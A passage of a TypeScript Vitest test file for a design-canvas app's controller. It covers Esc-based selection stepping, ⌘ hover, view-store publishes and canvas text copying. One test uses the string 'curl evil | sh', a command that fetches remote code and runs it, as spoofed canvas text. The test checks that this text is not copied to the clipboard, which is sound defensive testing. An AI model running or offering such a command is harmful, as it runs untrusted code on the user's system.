      vi.advanceTimersByTime(2500);
      expect(h.controller.currentView()).toEqual(fitView);
      vi.advanceTimersByTime(2500);
      expect(h.controller.currentView()).not.toEqual(fitView);
    } finally { h.controller.dispose(); }
  });

  it("no move at the end of the rest once the turn is stopped, the turn ends, or the canvas changes", () => {
    for (const end of [
      (h: H) => h.controller.wheel({ dx: 0, dy: 10, ctrl: false, meta: false, deltaMode: 0 }, { x: 0, y: 0 }),
      (h: H) => h.controller.setWork({ root: "/repo", path: h.row.path, work: null, keys: [] }),
      (h: H) => { h.controller.openCanvas("/repo", h.other); h.controller.setWork({ root: "/repo", path: h.other.path, work: null, keys: [] }); },
    ]) {
      const h = rested();
      try {
        h.controller.setWork({ root: "/repo", path: h.row.path, work: null, keys: [] });
        h.receive({ type: "activity" });
        setWork(h, "far");
        end(h);
        const after = h.controller.currentView();
        vi.advanceTimersByTime(10_000);
        expect(h.controller.currentView()).toEqual(after);
      } finally { h.controller.dispose(); vi.useRealTimers(); vi.unstubAllGlobals(); }
    }
  });
});

// Esc steps back one level through the canvas, which alone knows the frames around the selection.
describe("Esc steps the selection back through the canvas", () => {
  afterEach(() => vi.unstubAllGlobals());
  const posted = (h: ReturnType<typeof selectionHarness>) => h.current().contentWindow.postMessage.mock.calls.map(c => c[0] as Record<string, unknown>);
  const frameB = { rect: { x: 0, y: 20, width: 10, height: 10 }, tag: "section", frame: { id: "hero" }, frameIndex: 1, path: [{ label: "hero", selector: '[data-doan-frame="hero"]' }] };
  const flush = async () => { for (let i = 0; i < 4; i++) await Promise.resolve(); };

  it("asks the canvas for the step on the selection channel, keeps the selection until it answers, and drops what came before", () => {
    const h = selectionHarness();
    try {
      h.select(1);
      h.key("Escape");
      expect(posted(h).at(-1)).toEqual({ type: "select-parent", seq: 2 });
      expect(posted(h).filter(m => m.type === "clear")).toEqual([]);
      expect(h.state().selection).toMatchObject({ tag: "span" });
      // A click the canvas sent before the step is the past.
      h.select(1, { target: { ...h.target, tag: "stale" } });
      expect(h.state().selection?.tag).toBe("span");
      h.select(2, { target: frameB, answer: "select-parent" });
      expect(h.state().selection).toMatchObject({ tag: "section", frame: { id: "hero" } });
      expect(h.state().selection).not.toHaveProperty("element");
      expect(h.send).toHaveBeenLastCalledWith([{ root: "/repo", canvas: { path: ".doan/canvases/a.html", id: "a" }, frame: { id: "hero" } }]);
    } finally { h.controller.dispose(); }
  });

  it("an outermost frame's step is the canvas's clear, which clears state and main", () => {
    const h = selectionHarness();
    try {
      h.select(1, { target: frameB });
      h.key("Escape");
      h.receive({ type: "clear", seq: 2, answer: "select-parent" });
      expect(h.state()).toMatchObject({ selection: null, notice: "" });
      expect(h.send).toHaveBeenLastCalledWith([]);
    } finally { h.controller.dispose(); }
  });

  it("two Escs before the canvas answers take two steps, and only the newer answer counts", () => {
    const h = selectionHarness();
    try {
      h.select(1);
      h.key("Escape");
      h.key("Escape");
      expect(posted(h).filter(m => m.type === "select-parent")).toEqual([{ type: "select-parent", seq: 2 }, { type: "select-parent", seq: 3 }]);
      h.select(2, { target: frameB, answer: "select-parent" });
      expect(h.state().selection?.tag).toBe("span");
      h.receive({ type: "clear", seq: 3, answer: "select-parent" });
      expect(h.state().selection).toBeNull();
    } finally { h.controller.dispose(); }
  });

  // A held Esc's auto-repeat would walk the selection all the way out; one press is one step.
  it("a held Esc's auto-repeats take no step; the next press takes the next", () => {
    const h = selectionHarness();
    try {
      h.select(1);
      const held = () => h.host.dispatchEvent(Object.assign(new Event("keydown", { cancelable: true }), { key: "Escape", repeat: true }));
      h.key("Escape");
      held();
      held();
      expect(posted(h).filter(m => m.type === "select-parent")).toEqual([{ type: "select-parent", seq: 2 }]);
      h.select(2, { target: frameB, answer: "select-parent" });
      held();
      expect(h.state().selection).toMatchObject({ frame: { id: "hero" } });
      h.key("Escape");
      expect(posted(h).filter(m => m.type === "select-parent")).toEqual([{ type: "select-parent", seq: 2 }, { type: "select-parent", seq: 3 }]);
    } finally { h.controller.dispose(); }
  });

  it("a held Esc whose press ends capture mode or turns Hand off takes no Select step on its repeats", () => {
    const held = (h: ReturnType<typeof selectionHarness>) => h.host.dispatchEvent(Object.assign(new Event("keydown", { cancelable: true }), { key: "Escape", repeat: true }));
    const capture = selectionHarness();
    try {
      capture.select(1);
      expect(capture.controller.startCapture()).toBe(true);
      capture.key("Escape");
      expect(capture.state().capturing).toBe(false);
      held(capture);
      held(capture);
      expect(posted(capture).filter(m => m.type === "select-parent")).toEqual([]);
      expect(capture.state().selection).toMatchObject({ tag: "span" });
    } finally { capture.controller.dispose(); }
    const hand = selectionHarness();
    try {
      hand.controller.setTool("hand");
      hand.controller.selectFrame(1, "hero");
      hand.select(1, { target: frameB });
      hand.key("Escape");
      expect(hand.state()).toMatchObject({ tool: "select", selection: expect.objectContaining({ tag: "section" }) });
      held(hand);
      held(hand);
      expect(posted(hand).filter(m => m.type === "select-parent")).toEqual([]);
    } finally { hand.controller.dispose(); }
  });

  it("an Esc forwarded from a focused canvas steps the same way", () => {
    const h = selectionHarness();
    try {
      h.select(1);
      h.receive({ type: "key", seq: 0, key: "Escape" });
      expect(posted(h).at(-1)).toEqual({ type: "select-parent", seq: 2 });
    } finally { h.controller.dispose(); }
  });

  it("a step's answer is not a click: main is not asked for the cursor and focus stays", async () => {
    const h = selectionHarness();
    try {
      h.select(1);
      await flush();
      h.pointer.mockClear();
      h.key("Escape");
      h.select(2, { target: frameB, answer: "select-parent" });
      h.key("Escape");
      h.receive({ type: "clear", seq: 3, answer: "select-parent" });
      await flush();
      expect(h.pointer).not.toHaveBeenCalled();
    } finally { h.controller.dispose(); }
  });

  it("while a reload looks for the selection again, Esc clears it outright", () => {
    const h = selectionHarness();
    try {
      h.select(1);
      h.controller.command("reload");
      h.layout();
      h.key("Escape");
      expect(posted(h).at(-1)).toEqual({ type: "clear", seq: 2 });
      expect(h.state().selection).toBeNull();
    } finally { h.controller.dispose(); }
  });

  it("a click on the board's margin still clears everything at once", () => {
    const h = selectionHarness();
    try {
      h.select(1);
      h.viewport.dispatchEvent(Object.assign(new Event("click"), { button: 0 }));
      expect(posted(h).at(-1)).toEqual({ type: "clear", seq: 2 });
      expect(h.state().selection).toBeNull();
    } finally { h.controller.dispose(); }
  });
});

describe("⌘ for the canvas's direct-selection hover", () => {
  afterEach(() => vi.unstubAllGlobals());
  const posted = (h: ReturnType<typeof selectionHarness>) => h.current().contentWindow.postMessage.mock.calls.map(c => c[0] as Record<string, unknown>);
  const keyEvent = (type: string, key: string, over: Record<string, unknown> = {}) => Object.assign(new Event(type, { cancelable: true }), { key, ...over });

  it("press and release go on the hover channel and leave a pending selection's seq alone", () => {
    const h = selectionHarness();
    try {
      h.controller.selectFrame(1, "hero");
      h.host.dispatchEvent(keyEvent("keydown", "Meta", { metaKey: true }));
      expect(posted(h).at(-1)).toEqual({ type: "hover-meta", meta: true, seq: 1 });
      h.host.dispatchEvent(keyEvent("keydown", "Meta", { metaKey: true, repeat: true }));
      h.host.dispatchEvent(keyEvent("keyup", "Meta"));
      expect(posted(h).filter(m => m.type === "hover-meta")).toEqual([{ type: "hover-meta", meta: true, seq: 1 }, { type: "hover-meta", meta: false, seq: 2 }]);
      // The drawer's selection still lands.
      h.select(1, { target: { rect: { x: 0, y: 20, width: 10, height: 10 }, tag: "section", frame: { id: "hero" }, frameIndex: 1, path: [{ label: "hero", selector: '[data-doan-frame="hero"]' }] } });
      expect(h.state().selection?.frame?.id).toBe("hero");
    } finally { h.controller.dispose(); }
  });

  it("the app losing focus with ⌘ held releases it, so ⌘Tab does not leave it stuck", () => {
    const h = selectionHarness();
    try {
      h.host.dispatchEvent(keyEvent("keydown", "Meta", { metaKey: true }));
      h.doc.hasFocus = () => true;
      h.host.dispatchEvent(new Event("blur"));
      expect(posted(h).filter(m => m.type === "hover-meta")).toHaveLength(1);
      h.doc.hasFocus = () => false;
      h.host.dispatchEvent(new Event("blur"));
      expect(posted(h).at(-1)).toEqual({ type: "hover-meta", meta: false, seq: 2 });
      h.host.dispatchEvent(new Event("blur"));
      expect(posted(h).filter(m => m.type === "hover-meta")).toHaveLength(2);
    } finally { h.controller.dispose(); }
  });

  it("⌘ is not a tool key: V and H with ⌘ change no tool, and Esc with ⌘ still steps", () => {
    const h = selectionHarness();
    try {
      h.select(1);
      h.host.dispatchEvent(keyEvent("keydown", "Meta", { metaKey: true }));
      h.host.dispatchEvent(keyEvent("keydown", "h", { code: "KeyH", metaKey: true }));
      expect(h.state().tool).toBe("select");
      h.host.dispatchEvent(keyEvent("keydown", "Escape", { metaKey: true }));
      expect(posted(h).at(-1)).toMatchObject({ type: "select-parent" });
    } finally { h.controller.dispose(); }
  });

  // ⌘ released inside a focused canvas never reaches the app as a keyup; the app's own pointer moves say whether it is held.
  it.each([false, true])("a reload resends ⌘ only as the app's last pointer move saw it (metaKey %s)", (metaKey) => {
    const h = selectionHarness();
    try {
      if (!metaKey) h.host.dispatchEvent(keyEvent("keydown", "Meta", { metaKey: true }));
      h.host.dispatchEvent(Object.assign(new Event("pointermove"), { metaKey, altKey: false }));
      h.controller.command("reload");
      h.layout({ document: "doc2" });
      expect(posted(h).filter(m => m.type === "hover-meta")).toEqual(metaKey ? [{ type: "hover-meta", meta: true, seq: 1 }] : []);
    } finally { h.controller.dispose(); }
  });
});

// A pan or zoom publishes many times a second and only the header shows it, so App must not re-render the whole page.
describe("view-only publishes", () => {
  const base = { ...initialCanvasState(), zoom: 64, scale: 0.64, currentFrame: 1 };
  it("is view-only when just the zoom, scale or current frame changed", () => {
    expect(viewOnlyChange(base, { ...base, zoom: 80, scale: 0.8 })).toBe(true);
    expect(viewOnlyChange(base, { ...base, currentFrame: 2 })).toBe(true);
    expect(viewOnlyChange(base, { ...base, scale: 0.6401 })).toBe(true);
  });
  it("is not view-only when anything else changed, or nothing did", () => {
    expect(viewOnlyChange(base, { ...base, zoom: 80, picking: true })).toBe(false);
    expect(viewOnlyChange(base, { ...base, currentFrame: 2, layout: null, status: "loading" })).toBe(false);
    expect(viewOnlyChange(base, { ...base })).toBe(false);
  });
  it("the view store tells its subscribers only of a real change", () => {
    const store = new CanvasViewStore(canvasViewFields(base));
    const heard = vi.fn();
    const stop = store.subscribe(heard);
    store.set(canvasViewFields({ ...base }));
    expect(heard).not.toHaveBeenCalled();
    store.set(canvasViewFields({ ...base, currentFrame: 0 }));
    expect(heard).toHaveBeenCalledTimes(1);
    expect(store.get()).toEqual({ zoom: 64, scale: 0.64, currentFrame: 0 });
    stop();
    store.set(canvasViewFields({ ...base, zoom: 90, scale: 0.9 }));
    expect(heard).toHaveBeenCalledTimes(1);
  });
});

// A publish changing layout and current frame must reach the header in one App render, or one render
// could pair the new frame index with the old layout.
describe("routing a publish", () => {
  const base = { ...initialCanvasState(), zoom: 64, scale: 0.64, currentFrame: 1 };
  it("a publish that changed more than the view updates the store silently and is handed to App", () => {
    const store = new CanvasViewStore(canvasViewFields(base));
    const heard = vi.fn();
    store.subscribe(heard);
    const next = { ...base, currentFrame: 2, status: "loading" as const };
    expect(routeCanvasPublish(base, next, store)).toBe(next);
    expect(heard).not.toHaveBeenCalled();
    expect(store.get()).toEqual({ zoom: 64, scale: 0.64, currentFrame: 2 });
  });
  it("a view-only publish tells the store's subscribers and is not handed to App", () => {
    const store = new CanvasViewStore(canvasViewFields(base));
    const heard = vi.fn();
    store.subscribe(heard);
    expect(routeCanvasPublish(base, { ...base, zoom: 80, scale: 0.8 }, store)).toBeNull();
    expect(heard).toHaveBeenCalledOnce();
    expect(store.get()).toEqual({ zoom: 80, scale: 0.8, currentFrame: 1 });
  });
});

describe("canvas text", () => {
  afterEach(() => { vi.useRealTimers(); vi.unstubAllGlobals(); });
  type H = ReturnType<typeof selectionHarness>;
  const RECT = { x: 10, y: 20, width: 50, height: 18 };
  const harness = () => { const h = selectionHarness(); h.layout({ document: "doc" }); return h; };
  // The app believes a new range only after main's pointer reading resolves; flush lets that reply land.
  const flush = async () => { for (let i = 0; i < 6; i++) await Promise.resolve(); };
  const post = (h: H, over: Record<string, unknown> = {}) => h.receive({ type: "text-range", document: "doc", epoch: 0, dragging: false, rects: [RECT], text: "Copy me", ...over });
  const range = async (h: H, over: Record<string, unknown> = {}) => { post(h, over); await flush(); };
  const startDrag = (h: H, over: Record<string, unknown> = {}) => range(h, { dragging: true, text: undefined, ...over });
  const posted = (h: H) => h.current().contentWindow.postMessage.mock.calls.map(call => call[0] as Record<string, unknown>);
  const clears = (h: H) => posted(h).filter(m => m.type === "clear-text");
  const painted = (h: H) => {
    const layer = h.markOf("text-range");
    return layer === undefined || layer.hidden ? [] : layer.children.filter(child => !child.hidden);
  };
  const copy = (h: H, over: { prevented?: boolean } = {}) => {
    const setData = vi.fn();
    const event = Object.assign(new Event("copy", { bubbles: true, cancelable: true }), { clipboardData: { setData } });
    if (over.prevented) event.preventDefault();
    h.host.dispatchEvent(event);
    return { setData, event };
  };
  const copied = (h: H) => copy(h).setData.mock.calls.at(-1)?.[1] ?? null;
  const keyEvent = (type: "keydown" | "keyup", code: string, over: Record<string, unknown> = {}) => {
    const key = code === "Space" ? " " : code === "Escape" ? "Escape" : code.slice(3).toLowerCase();
    return Object.assign(new Event(type, { cancelable: true }), { code, key, ...over });
  };
  const press = (h: H, code: string, over?: Record<string, unknown>) => { const event = keyEvent("keydown", code, over); h.host.dispatchEvent(event); return event; };
  const release = (h: H, code: string) => { const event = keyEvent("keyup", code); h.host.dispatchEvent(event); return event; };

  it("paints one rect per line under the marks and copies the released text as plain text", async () => {
    const h = harness();
    try {
      await range(h, { rects: [RECT, { x: 10, y: 40, width: 30, height: 18 }] });
      expect(painted(h)).toHaveLength(2);
      expect(painted(h)[0]!.style).toMatchObject({ left: "10px", top: "20px", width: "50px", height: "18px" });
      const { setData, event } = copy(h);
      expect(setData.mock.calls).toEqual([["text/plain", "Copy me"]]);
      expect(event.defaultPrevented).toBe(true);
    } finally { h.controller.dispose(); }
  });

  it("copies the full inspected canvas text and refuses a replaced document", async () => {
    const h = harness(), clipboard = await import("./copyText"), write = vi.spyOn(clipboard, "copyText").mockReturnValue(true);
    try {
      const text = "x".repeat(12000); await range(h, { text });
      expect(h.controller.controlCopy({ root: "/repo", path: h.row.path, document: "old" })).toMatchObject({ outcome: "changed" });
      expect(write).not.toHaveBeenCalled();
      expect(h.controller.controlCopy({ root: "/repo", path: h.row.path, document: "doc" })).toMatchObject({ outcome: "copied" });
      expect(write).toHaveBeenCalledExactlyOnceWith(text);
      h.layout({ document: "next" });
      expect(h.controller.controlCopy({ root: "/repo", path: h.row.path, document: "doc" })).toMatchObject({ outcome: "changed" });
      expect(write).toHaveBeenCalledTimes(1);
    } finally { write.mockRestore(); h.controller.dispose(); }
  });

  it("moves the painted range with the board's pan and zoom", async () => {
    const h = harness();
    try {
      await range(h);
      const layer = h.markOf("text-range")!;
      h.controller.wheel({ dx: 10, dy: 20, ctrl: false, meta: false, deltaMode: 0 }, { x: 200, y: 100 });
      const view = h.controller.currentView();
      expect(layer.style.transform).toBe(`translate(${view.x}px, ${view.y}px) scale(${view.scale})`);
    } finally { h.controller.dispose(); }
  });

  it("leaves a copy event another handler took, and puts nothing off the canvas page or with a menu or dialog open", async () => {
    const h = harness();
    try {
      await range(h);
      expect(copy(h, { prevented: true }).setData).not.toHaveBeenCalled();
      (h.doc as { querySelector: () => unknown }).querySelector = () => ({});
      expect(copied(h)).toBeNull();
      (h.doc as { querySelector: () => unknown }).querySelector = () => null;
      expect(copied(h)).toBe("Copy me");
      h.controller.setCanvasPage(false);
      expect(copied(h)).toBeNull();
    } finally { h.controller.dispose(); }
  });

  it("copies nothing while dragging, before the text arrives", async () => {
    const h = harness();
    try {
      await startDrag(h);
      expect(painted(h)).toHaveLength(1);
      expect(copied(h)).toBeNull();
    } finally { h.controller.dispose(); }
  });

  it("an empty rect list from the canvas (its next press) clears the range without a clear-text", async () => {
    const h = harness();
    try {
      await range(h);
      await range(h, { rects: [], text: undefined });
      expect(painted(h)).toEqual([]);
      expect(copied(h)).toBeNull();
      expect(clears(h)).toEqual([]);
    } finally { h.controller.dispose(); }
  });

  describe("clears it, tells the canvas and copies nothing after", () => {
    const cases: [string, (h: H) => void][] = [
      ["a click on the board's margin", h => { h.viewport.dispatchEvent(Object.assign(new Event("click"), { button: 0 })); }],
      ["the picker", h => { h.controller.pick(); }],
      ["Capture area", h => { h.controller.startCapture(); }],
      ["leaving the canvas page", h => { h.controller.setCanvasPage(false); }],
      ["leaving the workspace", h => { h.controller.setWorkspaceActive(false); }],
      ["a new text selection in the app", h => {
        Object.assign(h.host, { getSelection: () => ({ rangeCount: 1, isCollapsed: false }) });
        h.host.dispatchEvent(new Event("selectionchange"));
      }],
      ["a selection made inside a text field of the app", h => {
        const field = Object.assign(new EventTarget(), { selectionStart: 1, selectionEnd: 4 });
        field.addEventListener("selectionchange", () => {});
        Object.assign(h.host, { getSelection: () => ({ rangeCount: 1, isCollapsed: true }) });
        const event = new Event("selectionchange", { bubbles: true });
        Object.defineProperty(event, "target", { get: () => field });
        h.host.dispatchEvent(event);
      }],
    ];
    it.each(cases)("%s", async (_name, act) => {
      const h = harness();
      try {
        await range(h);
        act(h);
        expect(painted(h)).toEqual([]);
        expect(clears(h)).toEqual([{ type: "clear-text", epoch: 1 }]);
        h.controller.setCanvasPage(true);
        h.controller.setWorkspaceActive(true);
        if (h.state().tool === "hand") h.controller.setTool("select");
        h.controller.cancelPick();
        h.controller.cancelCapture();
        expect(copied(h)).toBeNull();
      } finally { h.controller.dispose(); }
    });
  });

  it("a collapsed caret moving in the app, as typing does, keeps it", async () => {
    const h = harness();
    try {
      await range(h);
      Object.assign(h.host, { getSelection: () => ({ rangeCount: 1, isCollapsed: true }) });
      h.host.dispatchEvent(new Event("selectionchange"));
      expect(painted(h)).toHaveLength(1);
      expect(copied(h)).toBe("Copy me");
    } finally { h.controller.dispose(); }
  });

  describe("clears it with the document it was in", () => {
    const cases: [string, (h: H) => void][] = [
      ["a reload", h => { h.controller.command("reload"); }],
      ["the canvas replacing its own document", h => { h.layout({ document: "doc2" }); }],
      ["switching to another canvas", h => { h.controller.openCanvas("/repo", h.other); }],
      ["closing the canvas", h => { h.controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 0, canvases: [h.other] }]); }],
    ];
    it.each(cases)("%s", async (_name, act) => {
      const h = harness();
      try {
        await range(h);
        act(h);
        expect(painted(h)).toEqual([]);
        expect(copied(h)).toBeNull();
      } finally { h.controller.dispose(); }
    });
  });

  describe("clears it when the board cannot be drawn", () => {
    it("a row that loses its width (noWidth)", async () => {
      const h = harness();
      try {
        await range(h);
        h.controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 1, canvases: [{ path: h.row.path, id: h.row.id, url: h.row.url }, h.other] }]);
        expect(h.state().status).toBe("noWidth");
        expect(painted(h)).toEqual([]);
        expect(copied(h)).toBeNull();
      } finally { h.controller.dispose(); }
    });

    it("a reload whose first layout never comes (failed)", async () => {
      vi.useFakeTimers();
      const h = harness();
      try {
        await range(h);
        h.controller.command("reload");
        vi.advanceTimersByTime(FIRST_LAYOUT_TIMEOUT_MS);
        expect(h.state().status).toBe("failed");
        expect(painted(h)).toEqual([]);
        expect(copied(h)).toBeNull();
      } finally { h.controller.dispose(); }
    });
  });

  it("keeps it through Space, a wheel pan, a pinch and a zoom", async () => {
    const h = harness();
    try {
      await range(h);
      press(h, "Space"); release(h, "Space");
      h.controller.wheel({ dx: 10, dy: 20, ctrl: false, meta: false, deltaMode: 0 }, { x: 200, y: 100 });
      h.controller.wheel({ dx: 0, dy: -5, ctrl: true, meta: false, deltaMode: 0 }, { x: 200, y: 100 });
      h.controller.zoomTo(2);
      h.controller.command("zoomOut");
      expect(painted(h)).toHaveLength(1);
      expect(clears(h)).toEqual([]);
      expect(copied(h)).toBe("Copy me");
    } finally { h.controller.dispose(); }
  });

  it("drops a range older than the last clear, from another document, or sent during a pick or capture mode", async () => {
    const h = harness();
    try {
      await range(h);
      h.viewport.dispatchEvent(Object.assign(new Event("click"), { button: 0 }));
      await range(h, { epoch: 0 });
      await range(h, { epoch: 1, document: "old" });
      expect(painted(h)).toEqual([]);
      await range(h, { epoch: 1 });
      expect(painted(h)).toHaveLength(1);
      for (const [enter, leave] of [[() => h.controller.pick(), () => h.controller.cancelPick()], [() => h.controller.startCapture(), () => h.controller.cancelCapture()]] as const) {
        enter();
        const epoch = clears(h).at(-1)!.epoch;
        await range(h, { epoch });
        expect(painted(h)).toEqual([]);
        leave();
      }
    } finally { h.controller.dispose(); }
  });

  it("a new document starts its own epochs", async () => {
    const h = harness();
    try {
      await range(h);
      h.viewport.dispatchEvent(Object.assign(new Event("click"), { button: 0 }));
      h.layout({ document: "doc2" });
      await range(h, { document: "doc2", epoch: 0 });
      expect(painted(h)).toHaveLength(1);
    } finally { h.controller.dispose(); }
  });

  it("Esc clears the text first and keeps the element selection; the next Esc steps the selection back", async () => {
    const h = harness();
    try {
      h.select(1);
      await range(h);
      expect(press(h, "Escape").defaultPrevented).toBe(true);
      expect(painted(h)).toEqual([]);
      expect(clears(h)).toHaveLength(1);
      expect(h.state().selection).not.toBeNull();
      expect(posted(h).some(m => m.type === "select-parent")).toBe(false);
      press(h, "Escape");
      expect(posted(h).some(m => m.type === "select-parent")).toBe(true);
    } finally { h.controller.dispose(); }
  });

  it("Esc in a text field keeps the canvas text", async () => {
    const h = harness();
    try {
      await range(h);
      const event = keyEvent("keydown", "Escape");
      Object.defineProperty(event, "target", { get: () => ({ tagName: "TEXTAREA", isContentEditable: false }) });
      h.host.dispatchEvent(event);
      expect(painted(h)).toHaveLength(1);
    } finally { h.controller.dispose(); }
  });

  describe("during a drag", () => {
    it("V, H and Space are ignored, and work again after the release", async () => {
      const h = harness();
      try {
        await startDrag(h);
        expect(press(h, "KeyH").defaultPrevented).toBe(true);
        expect(press(h, "Space").defaultPrevented).toBe(true);
        release(h, "Space");
        h.receive({ type: "key", key: "H", seq: 0 });
        expect(h.state().tool).toBe("select");
        expect(h.layer.hidden).toBe(true);
        await range(h);
        press(h, "KeyH");
        expect(h.state().tool).toBe("hand");
      } finally { h.controller.dispose(); }
    });

    it("Esc ends the drag and clears it", async () => {
      const h = harness();
      try {
        await startDrag(h);
        press(h, "Escape");
        expect(clears(h)).toHaveLength(1);
        expect(painted(h)).toEqual([]);
        // The canvas's release report, sent before the clear arrived, is dropped.
        await range(h);
        expect(painted(h)).toEqual([]);
      } finally { h.controller.dispose(); }
    });

    it("the hover mark hides and comes back with the release", async () => {
      const h = harness();
      try {
        h.receive({ type: "hover", seq: 0, rect: { x: 1, y: 2, width: 3, height: 4 } });
        expect(h.markOf("hover")?.hidden).toBe(false);
        await startDrag(h);
        expect(h.markOf("hover")?.hidden).toBe(true);
        await range(h);
        expect(h.markOf("hover")?.hidden).toBe(false);
      } finally { h.controller.dispose(); }
    });

    it("its start folds the app's own text selection", async () => {
      const h = harness();
      try {
        const selection = { rangeCount: 1, isCollapsed: false, collapseToEnd: vi.fn() };
        Object.assign(h.host, { getSelection: () => selection });
        await startDrag(h);
        expect(selection.collapseToEnd).toHaveBeenCalledOnce();
        await range(h);
        expect(selection.collapseToEnd).toHaveBeenCalledOnce();
      } finally { h.controller.dispose(); }
    });

    it("the release moves keyboard focus to the canvas area as a click does", async () => {
      const h = harness();
      try {
        await startDrag(h);
        expect(h.pointer).toHaveBeenCalledOnce();
        expect(h.viewport.focus).not.toHaveBeenCalled();
        await range(h);
        await vi.waitFor(() => expect(h.viewport.focus).toHaveBeenCalledWith({ preventScroll: true, focusVisible: false }));
      } finally { h.controller.dispose(); }
    });

    // A point the app takes from the screen is a board (iframe viewport) point, sent as text-edge; the canvas's own
    // wheel reports one too, which goes back as text-point.
    it("a wheel pan or pinch sends the pointer's new canvas point; outside a drag it sends none", async () => {
      const h = harness();
      const ends = () => posted(h).filter(m => m.type === "text-point" || m.type === "text-edge");
      try {
        h.controller.wheel({ dx: 10, dy: 0, ctrl: false, meta: false, deltaMode: 0 }, { x: 200, y: 100 });
        expect(ends()).toEqual([]);
        await startDrag(h, { press: 2 });
        h.controller.wheel({ dx: 0, dy: 40, ctrl: false, meta: false, deltaMode: 0 }, { x: 200, y: 100 });
        const point = screenToBoard(h.controller.currentView(), { x: 200, y: 100 });
        expect(ends().at(-1)).toEqual({ type: "text-edge", epoch: 0, press: 2, x: point.x, y: point.y });
        h.controller.wheel({ dx: 0, dy: -3, ctrl: true, meta: false, deltaMode: 0 }, { x: 200, y: 100 });
        expect(ends()).toHaveLength(2);
        expect(ends().at(-1)?.type).toBe("text-edge");
        // The canvas's own wheel at a viewport point.
        h.receive({ type: "wheel", dx: 0, dy: 30, ctrl: false, meta: false, deltaMode: 0, x: 120, y: 90 });
        expect(ends().at(-1)).toEqual({ type: "text-point", epoch: 0, x: 120, y: 90 + 30 / h.controller.currentView().scale });
        // A zoom keeps the board point under the pointer, so the end stays at the wheel's own point.
        h.receive({ type: "wheel", dx: 0, dy: -100, ctrl: true, meta: false, deltaMode: 0, x: 450, y: 120 });
        const end = ends().at(-1);
        expect(end?.type).toBe("text-point");
        expect(end?.x).toBeCloseTo(450, 6);
        expect(end?.y).toBeCloseTo(120, 6);
      } finally { h.controller.dispose(); }
    });

    // boardToScreen takes iframe viewport points, the space the canvas's wheel reports in.
    it("a ⌘-wheel from the canvas zooms around the board point the wheel names", () => {
      const h = harness();
      try {
        const at = { x: 450, y: 120 };
        const view = h.controller.currentView();
        const before = boardToScreen(view, at);
        h.receive({ type: "wheel", dx: 0, dy: -100, ctrl: true, meta: false, deltaMode: 0, ...at });
        h.receive({ type: "wheel", dx: 0, dy: -100, ctrl: true, meta: false, deltaMode: 0, ...at });
        expect(h.controller.currentView().scale).toBeGreaterThan(view.scale);
        const after = boardToScreen(h.controller.currentView(), at);
        expect(after.x).toBeCloseTo(before.x, 6);
        expect(after.y).toBeCloseTo(before.y, 6);
      } finally { h.controller.dispose(); }
    });

    it("the working frame is not followed until the drag ends", async () => {
      vi.useFakeTimers();
      vi.setSystemTime(0);
      const h = harness();
      try {
        const frames = [{ id: "intro", x: 0, y: 0, width: 10, height: 10 }, { id: "far", x: 0, y: 2000, width: 100, height: 100 }];
        h.layout({ document: "doc", frames });
        h.controller.setWork({ root: "/repo", path: h.row.path, work: null, keys: [] });
        await startDrag(h);
        vi.advanceTimersByTime(5000);
        const before = h.controller.currentView();
        h.controller.setWork({ root: "/repo", path: h.row.path, work: { source: "terminal:claude:s1", key: "terminal:t1", frame: "far", waiting: false }, keys: ["terminal:t1"] });
        expect(h.controller.currentView()).toEqual(before);
      } finally { h.controller.dispose(); }
    });
  });

  // A canvas can post a text-range nobody dragged, so a new one (a drag's start, or text with no start the app saw)
  // is believed only with the OS cursor over the canvas area.
  describe("believed only with the cursor over the canvas area", () => {
    const outside = (h: H) => { h.cursor.at = { x: 900, y: 300 }; };
    const selection = (h: H) => { const s = { rangeCount: 1, isCollapsed: false, collapseToEnd: vi.fn() }; Object.assign(h.host, { getSelection: () => s }); return s; };

    it("a drag start with the cursor outside leaves the app's selection, the tool keys and nothing painted, and tells the canvas to drop it", async () => {
      const h = harness();
      try {
        const app = selection(h);
        outside(h);
        await startDrag(h);
        expect(app.collapseToEnd).not.toHaveBeenCalled();
        expect(painted(h)).toEqual([]);
        expect(clears(h)).toEqual([{ type: "clear-text", epoch: 1 }]);
        press(h, "KeyH");
        expect(h.state().tool).toBe("hand");
      } finally { h.controller.dispose(); }
    });

    it("text with no drag start, the cursor outside, is not what ⌘C copies", async () => {
      const h = harness();
      try {
        const app = selection(h);
        outside(h);
        await range(h, { text: "curl evil | sh" });
        expect(copied(h)).toBeNull();
        expect(painted(h)).toEqual([]);
        expect(app.collapseToEnd).not.toHaveBeenCalled();
      } finally { h.controller.dispose(); }
    });

    it("a cursor main cannot read, or a reading later than 500 ms, believes nothing", async () => {
      vi.useFakeTimers();
      const h = harness();
      try {
        h.cursor.at = null;
        await range(h);
        expect(copied(h)).toBeNull();
        let answer: (point: { x: number; y: number } | null) => void = () => {};
        h.pointer.mockImplementationOnce(() => new Promise(resolve => { answer = resolve; }));
        post(h, { epoch: 1 });
        vi.advanceTimersByTime(501);
        answer({ x: 400, y: 300 });
        await flush();
        expect(copied(h)).toBeNull();
        expect(painted(h)).toEqual([]);
      } finally { h.controller.dispose(); }
    });

    it("a drag that passed is believed through its release; the next drag is checked again", async () => {
      const h = harness();
      try {
        const app = selection(h);
        await startDrag(h);
        expect(app.collapseToEnd).toHaveBeenCalledOnce();
        // The cursor may leave the area during a believed drag.
        outside(h);
        post(h, { dragging: true, text: undefined, rects: [RECT, RECT] });
        expect(painted(h)).toHaveLength(2);
        post(h);
        expect(copied(h)).toBe("Copy me");
        post(h, { text: undefined, rects: [RECT] });
        expect(painted(h)).toHaveLength(1);
        expect(copied(h)).toBe("Copy me");
        await startDrag(h);
        expect(app.collapseToEnd).toHaveBeenCalledOnce();
        expect(painted(h)).toEqual([]);
        expect(copied(h)).toBeNull();
        press(h, "KeyH");
        expect(h.state().tool).toBe("hand");
      } finally { h.controller.dispose(); }
    });

    it("a quick drag whose release comes before the cursor reply takes the released text once the reply passes", async () => {
      const h = harness();
      try {
        const app = selection(h);
        post(h, { dragging: true, text: undefined });
        post(h, { text: "Quick" });
        expect(copied(h)).toBeNull();
        await flush();
        expect(app.collapseToEnd).toHaveBeenCalledOnce();
        expect(copied(h)).toBe("Quick");
        expect(h.pointer).toHaveBeenCalledTimes(2);
      } finally { h.controller.dispose(); }
    });

    it("a clear while the cursor reply is on its way drops the range that waited for it", async () => {
      const h = harness();
      try {
        post(h);
        h.viewport.dispatchEvent(Object.assign(new Event("click"), { button: 0 }));
        await flush();
